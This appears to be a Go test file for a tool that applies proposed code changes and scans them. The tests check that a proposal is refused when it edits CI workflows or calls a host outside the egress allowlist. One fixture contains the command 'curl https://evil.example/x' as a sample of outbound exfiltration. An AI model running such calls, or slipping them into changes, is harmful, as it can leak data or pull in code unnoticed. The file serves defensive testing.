package main

import (
	"bytes"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func runApply(t *testing.T, proposal string, dir string) (string, string, error) {
	t.Helper()
	p := filepath.Join(t.TempDir(), "proposal.json")
	if err := os.WriteFile(p, []byte(proposal), 0o644); err != nil {
		t.Fatal(err)
	}
	root := newRoot()
	var out, errOut bytes.Buffer
	root.SetOut(&out)
	root.SetErr(&errOut)
	root.SetArgs([]string{"apply", p, "--dir", dir})
	err := root.Execute()
	return out.String(), errOut.String(), err
}

// TestApplyCommandWritesACleanProposal: `factory apply` writes a proposal the scan passes.
func TestApplyCommandWritesACleanProposal(t *testing.T) {
	dir := t.TempDir()
	out, _, err := runApply(t, `{"task":"T1","changes":[{"path":"internal/x/x.go","content":"package x\n"}]}`, dir)
	if err != nil {
		t.Fatal(err)
	}
	if b, err := os.ReadFile(filepath.Join(dir, "internal/x/x.go")); err != nil || string(b) != "package x\n" {
		t.Fatalf("x.go = %q, %v", b, err)
	}
	if !strings.Contains(out, "applied 1 change(s) for T1") {
		t.Fatalf("out = %q", out)
	}
}

// TestApplyCommandRefusesAFlaggedProposal: a CI edit and a call to a host off the task's egress
// allowlist are both reported, nothing is written, and the exit code says "refused".
func TestApplyCommandRefusesAFlaggedProposal(t *testing.T) {
	dir := t.TempDir()
	_, errOut, err := runApply(t, `{"task":"T2","egress":["api.github.com"],"changes":[
		{"path":"main.go","content":"package main\n"},
		{"path":".github/workflows/x.yml","content":"on: push\n"},
		{"path":"run.sh","content":"curl https://evil.example/x\n"}]}`, dir)
	var ec interface{ ExitCode() int }
	if !errors.As(err, &ec) || ec.ExitCode() != 3 {
		t.Fatalf("err = %v, want a refusal with exit code 3", err)
	}
	for _, want := range []string{"ci-edit .github/workflows/x.yml", "exfiltration run.sh:1", "evil.example"} {
		if !strings.Contains(errOut, want) {
			t.Fatalf("stderr lacks %q:\n%s", want, errOut)
		}
	}
	if entries, _ := os.ReadDir(dir); len(entries) != 0 {
		t.Fatalf("refused proposal wrote %d entries", len(entries))
	}
}

// TestApplyCommandRejectsAnUnknownField: the proposal is read strictly.
func TestApplyCommandRejectsAnUnknownField(t *testing.T) {
	_, _, err := runApply(t, `{"task":"T3","approved":true,"changes":[{"path":"a","content":"b"}]}`, t.TempDir())
	if err == nil || !strings.Contains(err.Error(), "unknown field") {
		t.Fatalf("err = %v, want an unknown-field error", err)
	}
}

// TestLocalDispatcherSandboxRuntime: the local dispatcher accepts the opt-in box runtimes and
// names them when it refuses a runtime, and a service-backed one needs its service configured.
func TestLocalDispatcherSandboxRuntime(t *testing.T) {
	t.Setenv("FACTORY_SANDBOX_URL", "")
	t.Setenv("FACTORY_SANDBOX_TOKEN", "")
	for rt, wantErr := range map[string]string{
		"":             "",
		"local":        "",
		"docker":       "",
		"microsandbox": "FACTORY_SANDBOX_URL",
		"e2b":          "FACTORY_SANDBOX_URL",
		"firecracker":  `want local, "remote", "docker", "microsandbox" or "e2b"`,
	} {
		err := checkRuntime(rt)
		if wantErr == "" && err != nil || wantErr != "" && (err == nil || !strings.Contains(err.Error(), wantErr)) {
			t.Errorf("checkRuntime(%q) = %v, want %q", rt, err, wantErr)
		}
	}
}
